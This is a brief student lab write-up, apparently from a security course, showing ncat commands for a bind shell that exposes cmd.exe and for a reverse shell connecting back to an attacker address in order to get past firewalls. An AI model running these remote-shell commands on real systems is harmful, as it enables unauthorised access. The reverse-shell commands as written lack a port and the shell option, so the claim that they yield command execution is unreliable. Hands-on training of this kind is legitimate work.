Assignment: Week 5 - Using ncat to obtain a shell, exfiltrate data

In this lab we used ncat to start a listener on the target system. Then the attacking computer can connect to the target computer. 

 * Command For Target System:
```
ncat -l 8001 -e cmd.exe -v
```   
-l means listener

-v is verbose mode (shows information on shell setup)


 * Command For Attacking System:
```
ncat <target IP> 8001
```
8001 is the port that we will be connecting to

The attacker is now logged into the target system and can execute commands. However this first example only works on system with no firewall. 

## Reverse Shell

In this example the target system has a firewall enabled and does not allow inbound traffic. This takes advantage of the firewall still allowing outbound traffic. The target system will have to open a file that connects back to the attacking system. 

 * Attacker starts listener:
```
ncat -l 8080 -vv
```

 * Target System Will Connect To Attacker:
```
ncat -vv <attacker IP>
```

The attacker is now logged into the target system and can execute commands. This example works evades most firewalls because it takes advantage of outbound traffic. 